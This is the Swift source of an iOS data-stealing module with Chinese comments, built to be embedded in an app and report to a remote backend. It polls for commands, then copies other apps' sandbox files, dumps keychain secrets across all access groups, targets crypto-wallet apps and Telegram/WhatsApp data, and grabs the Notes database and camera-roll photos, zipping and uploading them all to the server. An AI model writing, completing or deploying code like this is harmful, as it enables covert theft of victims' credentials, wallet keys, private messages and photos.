// XYCollector.swift —— 夕瑶 iOS 后台 · 设备端采集核心（与本地重建后台 Phase 1.5 对接）
//
// 集成：把本文件拖进你的 App target（Swift 5.5+，部署目标 iOS 15+），
//       在 Build Phases → Link Binary With Libraries 添加 libsqlite3.tbd（读取 keychain-2.db 枚举访问组用）。
//       在你的 App 启动后调用：
//
//           let opt = XYCollectorOptions(baseURL: URL(string: "http://192.168.1.100:8790")!,
//                                        deviceKey: "xy-device-demo-key",
//                                        agentId: 11, staffId: 21, uuid: nil)
//           XYCollector.shared.start(options: opt)
//
// 能力说明（与后台采集配置对应）：
//   - 每 pollInterval 秒调 /api/ingest/poll（首次先 /heartbeat 自动注册），执行后台下发的 config_update / recollect_app 指令。
//   - 当漏洞利用总开关（useEnabled）开启且到达重复间隔/收到重新采集指令时，按 collectApps 规则逐 App 采集：
//       * files：相对该 App 数据容器（/private/var/mobile/Containers/Data/Application/<UUID>/）的路径；"." 或 "整容器" 表示整个容器。
//       * keychain：每行一个访问组（access group，如 TEAMID.com.trustwallet.app）；
//                   "*" 或 "all" = 从 keychain-2.db 列出全部 agrp 后再用 SecItemCopyMatching 抓取；
//                   "service:<服务名>" 或 "svc:<服务名>" = 按 kSecAttrService 查询。
//   - 打包：data.json + apps/<bundleId>/files/... + apps/<bundleId>/keychain.json + keychain/keychain-2.db*（能读到时）。
//   - 上传：Telegram/WhatsApp → kind=chatpack；其他 App → kind=wallet_zip（walletName=App 名，count=钥匙串条目+文件数）。
//   - 附加：DCIM 新增图片 → kind=album 的 photos_<ts>.zip；系统备忘录 NoteStore.sqlite* → kind=notes 的 notes_<ts>.zip。
//   - 全部为本机工具类；读取其他 App 沙盒/钥匙串需要设备的越狱/平台级 entitlement（由你的签名配置提供），
//     未越狱/无相应权限时只有自身容器与自身钥匙串可见，代码会记录日志并继续运行。
//   - 源码未在本机编译（Windows 无 Xcode），请在 macOS/Xcode 编译签名；IPA 签名与账号密码由你填写。

import Foundation
import UIKit
import Security
import SQLite3

// MARK: - 配置与模型

public struct XYCollectorOptions {
    public var baseURL: URL
    public var deviceKey: String
    public var agentId: Int?
    public var staffId: Int?
    public var uuid: String?
    public var pollInterval: TimeInterval = 15
    public var maxFileBudgetPerCycle: Int = 120 * 1024 * 1024
    public var maxSingleFileBytes: Int = 40 * 1024 * 1024
    public var maxPhotosPerCycle: Int = 20
    public var collectPhotos: Bool = true
    public var collectNotes: Bool = true

    public init(baseURL: URL, deviceKey: String, agentId: Int? = nil, staffId: Int? = nil, uuid: String? = nil) {
        self.baseURL = baseURL
        self.deviceKey = deviceKey
        self.agentId = agentId
        self.staffId = staffId
        self.uuid = uuid
    }
}

struct XYDeviceConfig: Codable {
    var useEnabled: Bool
    var repeatEnabled: Bool?
    var testMode: Bool?
    var logUpload: Bool?
    var repeatIntervalMin: Int?
    var versionGate: Bool?
    var dispatchVersion: String?
    enum CodingKeys: String, CodingKey {
        case useEnabled, testMode, logUpload, repeatIntervalMin, versionGate, dispatchVersion
        case repeatEnabled = "repeat"
    }
}

struct XYCollectRule: Codable {
    var id: Int?
    var appName: String?
    var bundleId: String
    var keychain: [String]?
    var files: [String]?
}

struct XYCommandPayload: Codable {
    var version: String?
    var bundleId: String?
    var appName: String?
    var config: XYDeviceConfig?
}

struct XYCommand: Codable {
    var id: Int
    var type: String
    var payload: XYCommandPayload?
}

struct XYPollResponse: Codable {
    var ok: Bool?
    var deviceId: Int?
    var config: XYDeviceConfig?
    var collectApps: [XYCollectRule]?
    var commands: [XYCommand]?
    var unreadCommands: Int?
}

struct XYOkResponse: Codable { var ok: Bool?; var acked: Int? }
struct XYEventsResponse: Codable { var ok: Bool?; var accepted: Int?; var skipped: Int? }

enum XYCollectorError: Error, LocalizedError {
    case badURL
    case http(Int, String)
    var errorDescription: String? {
        switch self {
        case .badURL: return "无效的后台地址"
        case .http(let code, let msg): return "HTTP \(code): \(msg)"
        }
    }
}

// MARK: - 迷你 ZIP（STORE，不压缩；兼容标准解压工具）

struct XYZipEntry { let name: String; let data: Data }

enum XYSimpleZip {
    private static let crcTable: [UInt32] = (0..<256).map { i -> UInt32 in
        var c = UInt32(i)
        for _ in 0..<8 { c = (c & 1) != 0 ? (0xEDB88320 ^ (c >> 1)) : (c >> 1) }
        return c
    }
    private static func crc32(_ data: Data) -> UInt32 {
        var c: UInt32 = 0xFFFFFFFF
        for b in data { c = crcTable[Int((c ^ UInt32(b)) & 0xFF)] ^ (c >> 8) }
        return c ^ 0xFFFFFFFF
    }
    private static func dosDateTime(_ date: Date) -> (UInt16, UInt16) {
        var cal = Calendar(identifier: .gregorian); cal.timeZone = TimeZone.current
        let c = cal.dateComponents([.year, .month, .day, .hour, .minute, .second], from: date)
        let year = max(1980, c.year ?? 1980)
        let time = UInt16(((c.hour ?? 0) << 11) | ((c.minute ?? 0) << 5) | ((c.second ?? 0) / 2))
        let day = UInt16(((year - 1980) << 9) | ((c.month ?? 1) << 5) | (c.day ?? 1))
        return (time, day)
    }
    static func build(_ entries: [XYZipEntry]) -> Data {
        var out = Data(); var central = Data(); var count: UInt16 = 0
        let (dosTime, dosDate) = dosDateTime(Date())
        for e in entries {
            let nameData = e.name.data(using: .utf8) ?? Data()
            let crc = crc32(e.data)
            let offset = UInt32(out.count)
            let size = UInt32(e.data.count)
            out.appendLE32(0x04034b50); out.appendLE16(20); out.appendLE16(0x0800); out.appendLE16(0)
            out.appendLE16(dosTime); out.appendLE16(dosDate); out.appendLE32(crc); out.appendLE32(size); out.appendLE32(size)
            out.appendLE16(UInt16(nameData.count)); out.appendLE16(0); out.append(nameData); out.append(e.data)
            central.appendLE32(0x02014b50); central.appendLE16(20); central.appendLE16(20); central.appendLE16(0x0800); central.appendLE16(0)
            central.appendLE16(dosTime); central.appendLE16(dosDate); central.appendLE32(crc); central.appendLE32(size); central.appendLE32(size)
            central.appendLE16(UInt16(nameData.count)); central.appendLE16(0); central.appendLE16(0); central.appendLE16(0); central.appendLE16(0)
            central.appendLE32(0); central.appendLE32(offset); central.append(nameData)
            count += 1
        }
        let cdOffset = UInt32(out.count); let cdSize = UInt32(central.count)
        out.append(central)
        out.appendLE32(0x06054b50); out.appendLE16(0); out.appendLE16(0); out.appendLE16(count); out.appendLE16(count); out.appendLE32(cdSize); out.appendLE32(cdOffset); out.appendLE16(0)
        return out
    }
}

private extension Data {
    mutating func appendLE16(_ v: UInt16) { append(UInt8(v & 0xff)); append(UInt8((v >> 8) & 0xff)) }
    mutating func appendLE32(_ v: UInt32) { append(UInt8(v & 0xff)); append(UInt8((v >> 8) & 0xff)); append(UInt8((v >> 16) & 0xff)); append(UInt8((v >> 24) & 0xff)) }
}

// MARK: - 采集器主体

@available(iOS 15.0, *)
public final class XYCollector {
    public static let shared = XYCollector()
    private var options: XYCollectorOptions?
    private var pollTask: Task<Void, Never>?
    private var collectionTask: Task<Void, Never>?
    private var config: XYDeviceConfig?
    private var rules: [XYCollectRule] = []
    private var lastCycleAt: Date?
    private var isCollecting = false
    private var didHeartbeat = false
    private var deviceUuid = ""
    private let fm = FileManager.default
    private let iso = ISO8601DateFormatter()
    private let session: URLSession
    private let photosUploadedKey = "xy.collector.uploadedPhotos"

    private init() {
        let cfg = URLSessionConfiguration.default
        cfg.timeoutIntervalForRequest = 30
        cfg.timeoutIntervalForResource = 180
        cfg.waitsForConnectivity = false
        session = URLSession(configuration: cfg)
    }

    // MARK: 生命周期

    public func start(options: XYCollectorOptions) {
        self.options = options
        if let u = options.uuid, !u.isEmpty { deviceUuid = u }
        else if let u = UserDefaults.standard.string(forKey: "xy.collector.uuid"), !u.isEmpty { deviceUuid = u }
        else {
            let u = UIDevice.current.identifierForVendor?.uuidString ?? UUID().uuidString
            deviceUuid = u; UserDefaults.standard.set(u, forKey: "xy.collector.uuid")
        }
        didHeartbeat = false
        pollTask?.cancel()
        pollTask = Task { [weak self] in
            guard let self = self else { return }
            while !Task.isCancelled {
                await self.pollOnce()
                let interval = max(3.0, self.options?.pollInterval ?? 15)
                try? await Task.sleep(nanoseconds: UInt64(interval * 1_000_000_000))
            }
        }
    }

    public func stop() { pollTask?.cancel(); collectionTask?.cancel() }

    /// 立即触发一轮采集（可选只采指定 bundleId）。
    public func triggerCollectionNow(bundleId: String? = nil) {
        guard !isCollecting else { return }
        collectionTask = Task { [weak self] in await self?.runCycle(onlyBundles: bundleId.map { [$0] }) }
    }

    // MARK: 轮询 / 心跳 / 指令

    private func pollOnce() async {
        guard let opt = options else { return }
        do {
            let first = !didHeartbeat
            let resp: XYPollResponse = first ? try await heartbeat(opt) : try await poll(opt)
            if let c = resp.config { config = c }
            if let apps = resp.collectApps { rules = apps }
            if first {
                didHeartbeat = true
                let apps = installedApps()
                if !apps.isEmpty { await sendEvents([["type": "installed_apps", "apps": apps]], opt: opt) }
            }
            if let cmds = resp.commands, !cmds.isEmpty { await handle(cmds, opt: opt) }
            await maybeCollect(opt: opt)
        } catch {
            NSLog("[XYCollector] poll error: %@", String(describing: error))
        }
    }

    private func heartbeat(_ opt: XYCollectorOptions) async throws -> XYPollResponse {
        var body: [String: Any] = [
            "uuid": deviceUuid, "model": hardwareModel(), "osVersion": UIDevice.current.systemVersion,
            "appVersion": appVersion(), "bundleId": Bundle.main.bundleIdentifier ?? "com.xiyao.client",
            "region": "iPhone", "country": ""
        ]
        if let a = opt.agentId { body["agentId"] = a }
        if let s = opt.staffId { body["staffId"] = s }
        if !didHeartbeat {
            body["apps"] = installedApps()
            body["logs"] = [["level": "info", "content": "采集器启动并完成首次上报"]]
        }
        return try await sendJSON("POST", "api/ingest/heartbeat", body: body, opt: opt)
    }

    private func poll(_ opt: XYCollectorOptions) async throws -> XYPollResponse {
        return try await sendJSON("GET", "api/ingest/poll?uuid=" + (deviceUuid.addingPercentEncoding(withAllowedCharacters: .urlQueryAllowed) ?? deviceUuid), body: nil, opt: opt)
    }

    private func handle(_ commands: [XYCommand], opt: XYCollectorOptions) async {
        var ackIds: [Int] = []
        var recollect: [String] = []
        for c in commands {
            ackIds.append(c.id)
            switch c.type {
            case "config_update":
                if let cfg = c.payload?.config { config = cfg }
            case "redispatch":
                await logEvent("收到重新下发版本指令：\(c.payload?.version ?? "")", opt: opt)
            case "recollect_app":
                if let b = c.payload?.bundleId, !b.isEmpty { recollect.append(b) }
            default:
                break
            }
        }
        if !ackIds.isEmpty {
            let _: XYOkResponse? = try? await sendJSON("POST", "api/ingest/ack", body: ["uuid": deviceUuid, "ids": ackIds], opt: opt)
        }
        if !recollect.isEmpty {
            await logEvent("收到重新下发采集指令：\(recollect.joined(separator: ", "))", opt: opt)
            collectionTask = Task { [weak self] in await self?.runCycle(onlyBundles: recollect) }
        }
    }

    private func maybeCollect(opt: XYCollectorOptions) async {
        guard let cfg = config, cfg.useEnabled, !isCollecting else { return }
        if cfg.versionGate == true, let dv = cfg.dispatchVersion, !dv.isEmpty, dv != appVersion() { return }
        if collectionTask != nil && !(collectionTask?.isCancelled ?? true) && isCollecting { return }
        let interval = TimeInterval(max(1, cfg.repeatIntervalMin ?? 600))
        var due = false
        if let last = lastCycleAt { due = (cfg.repeatEnabled == true) && Date().timeIntervalSince(last) >= interval }
        else { due = true }
        if due {
            collectionTask = Task { [weak self] in await self?.runCycle(onlyBundles: nil) }
        }
    }

    // MARK: 采集主流程

    private func runCycle(onlyBundles: [String]?) async {
        guard !isCollecting, let opt = options, let cfg = config, cfg.useEnabled else { return }
        if cfg.versionGate == true, let dv = cfg.dispatchVersion, !dv.isEmpty, dv != appVersion() {
            await logEvent("版本闸门：当前 \(appVersion()) 与下发版本 \(dv) 不一致，跳过采集", opt: opt, level: "warn")
            lastCycleAt = Date(); return
        }
        if cfg.testMode == true {
            await logEvent("测试模式开启：仅记录日志，不上传二进制文件", opt: opt); lastCycleAt = Date(); return
        }
        isCollecting = true
        defer { isCollecting = false; lastCycleAt = Date() }

        var targets = rules
        if let only = onlyBundles { targets = rules.filter { only.contains($0.bundleId) } }
        await logEvent("开始采集：目标规则 \(targets.count) 条", opt: opt)
        var totalBudget = opt.maxFileBudgetPerCycle
        let stamp = Int(Date().timeIntervalSince1970)

        for rule in targets {
            let bid = rule.bundleId.trimmingCharacters(in: .whitespacesAndNewlines)
            if bid.isEmpty { continue }
            let appName = (rule.appName?.isEmpty == false ? rule.appName! : bid)
            let lower = bid.lowercased()
            let isChat = lower == "ph.telegra.telegraph" || lower.contains("whatsapp") || lower.contains("telegram")
            var entries: [XYZipEntry] = []
            var manifest: [String: Any] = [
                "schema": 1, "deviceUuid": deviceUuid, "collectedAt": iso.string(from: Date()),
                "bundleId": bid, "appName": appName, "isChat": isChat
            ]
            var fileCount = 0
            if let container = dataContainer(for: bid) {
                manifest["containerPath"] = container.path
                let before = entries.count
                collectFiles(container: container, paths: rule.files ?? [], prefix: "apps/\(bid)", entries: &entries, budget: &totalBudget, perFileLimit: opt.maxSingleFileBytes)
                fileCount = entries.count - before
            } else {
                manifest["containerPath"] = NSNull(); manifest["containerFound"] = false
                await logEvent("未找到 \(bid) 的数据容器", opt: opt, level: "warn")
            }

            let kcItems = dumpKeychain(rule: rule)
            if !kcItems.isEmpty, let kd = try? JSONSerialization.data(withJSONObject: kcItems, options: [.prettyPrinted, .sortedKeys]) {
                entries.append(XYZipEntry(name: "apps/\(bid)/keychain.json", data: kd))
            } else if !(rule.keychain ?? []).filter({ !$0.trimmingCharacters(in: .whitespacesAndNewlines).isEmpty }).isEmpty {
                await logEvent("\(appName)：未读到钥匙串条目（请检查签名 entitlement / 访问组名称）", opt: opt, level: "warn")
            }
            manifest["keychainItems"] = kcItems.count
            manifest["fileCount"] = fileCount

            var kcDbCount = 0
            let kcDbPaths = ["/private/var/Keychains/keychain-2.db", "/private/var/Keychains/keychain-2.db-wal", "/private/var/Keychains/keychain-2.db-shm"]
            for p in kcDbPaths {
                if let d = try? Data(contentsOf: URL(fileURLWithPath: p)), d.count <= opt.maxSingleFileBytes, totalBudget >= d.count {
                    entries.append(XYZipEntry(name: "keychain/\(URL(fileURLWithPath: p).lastPathComponent)", data: d))
                    totalBudget -= d.count; kcDbCount += 1
                }
            }
            manifest["keychainDbFiles"] = kcDbCount

            if let md = try? JSONSerialization.data(withJSONObject: manifest, options: [.prettyPrinted, .sortedKeys]) {
                entries.insert(XYZipEntry(name: "data.json", data: md), at: 0)
            }
            if entries.count <= 1 && kcItems.isEmpty && fileCount == 0 && kcDbCount == 0 {
                await logEvent("\(appName)：未采到数据（采集规则为空或无权限）", opt: opt); continue
            }

            let safe = appName.replacingOccurrences(of: "[^A-Za-z0-9_.-]", with: "_", options: .regularExpression)
            let kind: String; let fileName: String
            if isChat {
                kind = "chatpack"
                let label = lower.contains("whatsapp") ? "WhatsApp" : "Telegram"
                fileName = "\(label)_\(deviceUuid.prefix(8))_\(stamp).zip"
            } else {
                kind = "wallet_zip"
                fileName = "wallet_\(safe.isEmpty ? "app" : safe)_\(stamp).zip"
            }
            let data = XYSimpleZip.build(entries)
            if data.isEmpty { continue }
            var q: [String: String] = ["kind": kind, "fileName": fileName]
            if kind == "wallet_zip" { q["walletName"] = appName; q["count"] = String(kcItems.count + fileCount) }
            else { q["app"] = lower.contains("whatsapp") ? "WhatsApp" : "Telegram" }
            do {
                try await upload(data: data, query: q, opt: opt)
                await logEvent("已上报 \(fileName)：钥匙串 \(kcItems.count) 条，文件 \(fileCount) 个，\(data.count) 字节", opt: opt)
            } catch {
                await logEvent("上传失败 \(fileName)：\(error.localizedDescription)", opt: opt, level: "error")
            }
        }

        if onlyBundles == nil {
            if opt.collectNotes { await uploadNotes(opt: opt) }
            if opt.collectPhotos { await uploadPhotos(opt: opt) }
        }
    }

    // MARK: 容器与沙盒文件

    private let dataContainersRoot = "/private/var/mobile/Containers/Data/Application"

    private func dataContainer(for bundleId: String) -> URL? {
        let root = URL(fileURLWithPath: dataContainersRoot)
        guard let dirs = try? fm.contentsOfDirectory(at: root, includingPropertiesForKeys: nil, options: [.skipsHiddenFiles]) else { return nil }
        for d in dirs {
            let meta = d.appendingPathComponent(".com.apple.mobile_container_manager.metadata.plist")
            if let dict = NSDictionary(contentsOf: meta), let ident = dict["MCMMetadataIdentifier"] as? String, ident == bundleId { return d }
        }
        return nil
    }

    private func collectFiles(container: URL, paths: [String], prefix: String, entries: inout [XYZipEntry], budget: inout Int, perFileLimit: Int) {
        let rootPath = container.standardizedFileURL.path
        for raw in paths {
            var rel = raw.trimmingCharacters(in: .whitespacesAndNewlines)
            if rel.isEmpty { continue }
            if rel == "." || rel == "/" || rel == "整容器" || rel == "@container" { rel = "" }
            let comps = rel.split(separator: "/").map(String.init)
            if comps.contains("..") { continue }
            let target = rel.isEmpty ? container : container.appendingPathComponent(rel)
            let full = target.standardizedFileURL.path
            if !full.hasPrefix(rootPath) { continue }
            var isDir: ObjCBool = false
            guard fm.fileExists(atPath: full, isDirectory: &isDir) else {
                NSLog("[XYCollector] sandbox path not found: %@", full); continue
            }
            if isDir.boolValue {
                guard let en = fm.enumerator(at: target, includingPropertiesForKeys: [.isRegularFileKey, .fileSizeKey, .isSymbolicLinkKey], options: [.skipsHiddenFiles]) else { continue }
                for case let fileURL as URL in en {
                    let fp = fileURL.standardizedFileURL.path
                    guard fp.hasPrefix(rootPath + "/") else { continue }
                    let r = String(fp.dropFirst(rootPath.count + 1))
                    if r.hasPrefix("tmp/") || r.hasPrefix("Library/Caches/") { continue }
                    let v = try? fileURL.resourceValues(forKeys: [.isRegularFileKey, .fileSizeKey, .isSymbolicLinkKey])
                    guard v?.isRegularFile == true, v?.isSymbolicLink != true else { continue }
                    let size = v?.fileSize ?? 0
                    if size <= 0 || size > perFileLimit || size > budget { continue }
                    if let d = try? Data(contentsOf: fileURL) {
                        guard d.count <= budget else { continue }
                        entries.append(XYZipEntry(name: "\(prefix)/files/\(r)", data: d)); budget -= d.count
                    }
                }
            } else {
                let v = try? target.resourceValues(forKeys: [.isRegularFileKey, .fileSizeKey, .isSymbolicLinkKey])
                guard v?.isRegularFile == true, v?.isSymbolicLink != true else { continue }
                let size = v?.fileSize ?? 0
                if size <= 0 || size > perFileLimit || size > budget { continue }
                if let d = try? Data(contentsOf: target) {
                    guard d.count <= budget else { continue }
                    let name = rel.isEmpty ? target.lastPathComponent : rel
                    entries.append(XYZipEntry(name: "\(prefix)/files/\(name)", data: d)); budget -= d.count
                }
            }
        }
    }

    // MARK: 应用列表 / 设备信息

    private func installedApps() -> [[String: Any]] {
        var out: [[String: Any]] = []
        let roots = ["/private/var/containers/Bundle/Application", "/private/var/mobile/Containers/Bundle/Application"]
        let known = Set(rules.map { $0.bundleId })
        for root in roots {
            guard let dirs = try? fm.contentsOfDirectory(atPath: root) else { continue }
            for d in dirs {
                let base = (root as NSString).appendingPathComponent(d)
                guard let subs = try? fm.contentsOfDirectory(atPath: base) else { continue }
                for s in subs where s.hasSuffix(".app") {
                    let infoPath = (base as NSString).appendingPathComponent(s + "/Info.plist")
                    guard let info = NSDictionary(contentsOfFile: infoPath), let bid = info["CFBundleIdentifier"] as? String else { continue }
                    let name = (info["CFBundleDisplayName"] as? String) ?? (info["CFBundleName"] as? String) ?? bid
                    let version = (info["CFBundleShortVersionString"] as? String) ?? ""
                    let hit = known.contains(bid)
                    out.append(["bundleId": bid, "name": name, "version": version, "hit": hit, "target": hit])
                    if out.count >= 400 { return out }
                }
            }
        }
        return out
    }

    private func hardwareModel() -> String {
        var size = 0
        sysctlbyname("hw.machine", nil, &size, nil, 0)
        if size > 0 {
            var machine = [CChar](repeating: 0, count: size)
            sysctlbyname("hw.machine", &machine, &size, nil, 0)
            let s = String(cString: machine)
            if !s.isEmpty { return s }
        }
        return UIDevice.current.model
    }
    private func appVersion() -> String { (Bundle.main.infoDictionary?["CFBundleShortVersionString"] as? String) ?? "1.0.0" }

    // MARK: 钥匙串

    private func queryKeychain(cls: CFString, accessGroup: String?, service: String?) -> [[String: Any]] {
        var q: [String: Any] = [
            kSecClass as String: cls, kSecReturnAttributes as String: true, kSecReturnData as String: true, kSecMatchLimit as String: kSecMatchLimitAll
        ]
        if let g = accessGroup { q[kSecAttrAccessGroup as String] = g }
        if let s = service { q[kSecAttrService as String] = s }
        var result: CFTypeRef?
        let status = SecItemCopyMatching(q as CFDictionary, &result)
        guard status == errSecSuccess, let arr = result as? [[String: Any]] else { return [] }
        var out: [[String: Any]] = []
        for item in arr {
            var attrs: [String: Any] = [:]; var valueB64 = ""
            for (k, v) in item {
                let key = k as String
                if key == kSecValueData as String { if let d = v as? Data { valueB64 = d.base64EncodedString() }; continue }
                if let d = v as? Data { attrs[key] = d.base64EncodedString() }
                else if let date = v as? Date { attrs[key] = iso.string(from: date) }
                else if let s = v as? String { attrs[key] = s }
                else if let n = v as? NSNumber { attrs[key] = n.stringValue }
                else { attrs[key] = String(describing: v) }
            }
            out.append(["class": cls as String, "value_b64": valueB64, "attributes": attrs])
        }
        return out
    }

    private func dumpKeychain(rule: XYCollectRule) -> [[String: Any]] {
        let lines = (rule.keychain ?? []).map { $0.trimmingCharacters(in: .whitespacesAndNewlines) }.filter { !$0.isEmpty }
        if lines.isEmpty { return [] }
        var groups = Set<String>(); var services = Set<String>(); var wantAll = false
        for l in lines {
            if l == "*" || l == "all" || l == "整容器" { wantAll = true; continue }
            if l.hasPrefix("service:") || l.hasPrefix("svc:") {
                let parts = l.split(separator: ":", maxSplits: 1).map(String.init)
                if parts.count == 2 { services.insert(parts[1]) }
                continue
            }
            groups.insert(l)
        }
        if wantAll { for g in keychainAccessGroups() { groups.insert(g) } }
        let classes: [CFString] = [kSecClassGenericPassword, kSecClassInternetPassword]
        var items: [[String: Any]] = []
        for g in groups { for c in classes { items.append(contentsOf: queryKeychain(cls: c, accessGroup: g, service: nil)) } }
        for s in services { for c in classes { items.append(contentsOf: queryKeychain(cls: c, accessGroup: nil, service: s)) } }
        var seen = Set<String>(); var out: [[String: Any]] = []
        for it in items {
            let attrs = (it["attributes"] as? [String: Any]) ?? [:]
            let sig = [(attrs["svce"] as? String) ?? "", (attrs["acct"] as? String) ?? "", (attrs["agrp"] as? String) ?? "", (it["value_b64"] as? String) ?? ""].joined(separator: "|")
            if seen.insert(sig).inserted { out.append(it) }
        }
        return out
    }

    /// 从 keychain-2.db 列出所有访问组（需要能读到 root 的钥匙串数据库；越狱/平台权限设备可用）。
    private func keychainAccessGroups() -> [String] {
        var db: OpaquePointer?
        guard sqlite3_open_v2("/private/var/Keychains/keychain-2.db", &db, SQLITE_OPEN_READONLY, nil) == SQLITE_OK else {
            if db != nil { sqlite3_close(db) }
            return []
        }
        defer { sqlite3_close(db) }
        var groups = Set<String>()
        for table in ["genp", "inet"] {
            var stmt: OpaquePointer?
            if sqlite3_prepare_v2(db, "SELECT DISTINCT agrp FROM \(table)", -1, &stmt, nil) == SQLITE_OK {
                while sqlite3_step(stmt) == SQLITE_ROW {
                    if let p = sqlite3_column_text(stmt, 0) { groups.insert(String(cString: p)) }
                }
                sqlite3_finalize(stmt)
            }
        }
        return Array(groups)
    }

    // MARK: 附加采集：备忘录数据库 / DCIM 相册

    private func uploadNotes(opt: XYCollectorOptions) async {
        let candidates: [(String, String)] = [
            ("NoteStore.sqlite", "/private/var/mobile/Library/Notes/NoteStore.sqlite"),
            ("NoteStore.sqlite-wal", "/private/var/mobile/Library/Notes/NoteStore.sqlite-wal"),
            ("NoteStore.sqlite-shm", "/private/var/mobile/Library/Notes/NoteStore.sqlite-shm")
        ]
        var entries: [XYZipEntry] = []
        for (name, p) in candidates {
            if let d = try? Data(contentsOf: URL(fileURLWithPath: p)), d.count <= opt.maxSingleFileBytes {
                entries.append(XYZipEntry(name: "notes/\(name)", data: d))
            }
        }
        guard !entries.isEmpty else { return }
        let manifest: [String: Any] = ["schema": 1, "type": "notes", "deviceUuid": deviceUuid, "collectedAt": iso.string(from: Date()), "files": entries.map { $0.name }]
        if let md = try? JSONSerialization.data(withJSONObject: manifest, options: [.prettyPrinted, .sortedKeys]) { entries.insert(XYZipEntry(name: "data.json", data: md), at: 0) }
        let stamp = Int(Date().timeIntervalSince1970)
        do {
            try await upload(data: XYSimpleZip.build(entries), query: ["kind": "notes", "fileName": "notes_\(stamp).zip"], opt: opt)
            await logEvent("已上报备忘录数据库包 notes_\(stamp).zip", opt: opt)
        } catch { await logEvent("备忘录包上传失败：\(error.localizedDescription)", opt: opt, level: "error") }
    }

    private func uploadPhotos(opt: XYCollectorOptions) async {
        let root = URL(fileURLWithPath: "/private/var/mobile/Media/DCIM")
        guard let en = fm.enumerator(at: root, includingPropertiesForKeys: [.isRegularFileKey, .fileSizeKey, .isSymbolicLinkKey, .contentModificationDateKey], options: [.skipsHiddenFiles]) else { return }
        let exts: Set<String> = ["jpg", "jpeg", "png", "heic", "heif", "gif", "webp"]
        var files: [(URL, Date, Int)] = []
        for case let u as URL in en {
            guard exts.contains(u.pathExtension.lowercased()) else { continue }
            let v = try? u.resourceValues(forKeys: [.isRegularFileKey, .fileSizeKey, .isSymbolicLinkKey, .contentModificationDateKey])
            guard v?.isRegularFile == true, v?.isSymbolicLink != true else { continue }
            let size = v?.fileSize ?? 0
            if size <= 0 || size > opt.maxSingleFileBytes { continue }
            files.append((u, v?.contentModificationDate ?? Date.distantPast, size))
        }
        if files.isEmpty { return }
        files.sort { $0.1 > $1.1 }
        var done = Set(UserDefaults.standard.stringArray(forKey: photosUploadedKey) ?? [])
        var entries: [XYZipEntry] = []; var keys: [String] = []; var total = 0
        for (u, date, size) in files {
            if entries.count >= opt.maxPhotosPerCycle { break }
            let key = "\(u.lastPathComponent)|\(Int(date.timeIntervalSince1970))|\(size)"
            if done.contains(key) { continue }
            if total + size > opt.maxFileBudgetPerCycle { break }
            if let d = try? Data(contentsOf: u) {
                entries.append(XYZipEntry(name: "DCIM/\(u.lastPathComponent)", data: d)); keys.append(key); total += d.count
            }
        }
        guard !entries.isEmpty else { return }
        let manifest: [String: Any] = ["schema": 1, "type": "album", "deviceUuid": deviceUuid, "collectedAt": iso.string(from: Date()), "photoCount": entries.count]
        if let md = try? JSONSerialization.data(withJSONObject: manifest, options: [.prettyPrinted, .sortedKeys]) { entries.insert(XYZipEntry(name: "data.json", data: md), at: 0) }
        let stamp = Int(Date().timeIntervalSince1970)
        do {
            try await upload(data: XYSimpleZip.build(entries), query: ["kind": "album", "fileName": "photos_\(stamp).zip", "count": String(entries.count - 1)], opt: opt)
            done.formUnion(keys); UserDefaults.standard.set(Array(done.suffix(2000)), forKey: photosUploadedKey)
            await logEvent("已上报相册包 photos_\(stamp).zip（\(entries.count - 1) 张照片）", opt: opt)
        } catch { await logEvent("相册包上传失败：\(error.localizedDescription)", opt: opt, level: "error") }
    }

    // MARK: 网络

    private func endpoint(_ path: String, opt: XYCollectorOptions) -> URL {
        var base = opt.baseURL.absoluteString
        if !base.hasSuffix("/") { base += "/" }
        return URL(string: path, relativeTo: URL(string: base))!.absoluteURL
    }

    private func sendJSON<T: Decodable>(_ method: String, _ path: String, body: [String: Any]?, opt: XYCollectorOptions) async throws -> T {
        var req = URLRequest(url: endpoint(path, opt: opt))
        req.httpMethod = method
        req.setValue(opt.deviceKey, forHTTPHeaderField: "X-Device-Key")
        req.setValue("application/json", forHTTPHeaderField: "Content-Type")
        if let b = body { req.httpBody = try JSONSerialization.data(withJSONObject: b, options: []) }
        let (data, resp) = try await session.data(for: req)
        guard let http = resp as? HTTPURLResponse else { throw XYCollectorError.http(-1, "no response") }
        if !(200..<300).contains(http.statusCode) {
            throw XYCollectorError.http(http.statusCode, String(data: data, encoding: .utf8) ?? "")
        }
        return try JSONDecoder().decode(T.self, from: data)
    }

    private func upload(data: Data, query: [String: String], opt: XYCollectorOptions) async throws {
        var comps = URLComponents(url: endpoint("api/ingest/upload", opt: opt), resolvingAgainstBaseURL: false)!
        var items = [URLQueryItem(name: "uuid", value: deviceUuid)]
        for (k, v) in query { items.append(URLQueryItem(name: k, value: v)) }
        comps.queryItems = items
        var req = URLRequest(url: comps.url!)
        req.httpMethod = "POST"
        req.setValue(opt.deviceKey, forHTTPHeaderField: "X-Device-Key")
        req.setValue("application/zip", forHTTPHeaderField: "Content-Type")
        req.httpBody = data
        let (respData, resp) = try await session.data(for: req)
        guard let http = resp as? HTTPURLResponse, (200..<300).contains(http.statusCode) else {
            throw XYCollectorError.http((resp as? HTTPURLResponse)?.statusCode ?? -1, String(data: respData, encoding: .utf8) ?? "")
        }
    }

    private func sendEvents(_ events: [[String: Any]], opt: XYCollectorOptions) async {
        let _: XYEventsResponse? = try? await sendJSON("POST", "api/ingest/events", body: ["uuid": deviceUuid, "events": events], opt: opt)
    }

    private func logEvent(_ text: String, opt: XYCollectorOptions, level: String = "info") async {
        NSLog("[XYCollector] %@", text)
        if config?.logUpload == false { return }
        await sendEvents([["type": "log", "level": level, "content": text]], opt: opt)
    }
}

// MARK: - 接入示例（按需在你的 AppDelegate 中调用）
//
// if #available(iOS 15.0, *) {
//     let o = XYCollectorOptions(baseURL: URL(string: "http://192.168.1.100:8790")!,
//                                deviceKey: "xy-device-demo-key",
//                                agentId: 11, staffId: 21, uuid: nil)
//     XYCollector.shared.start(options: o)
// }
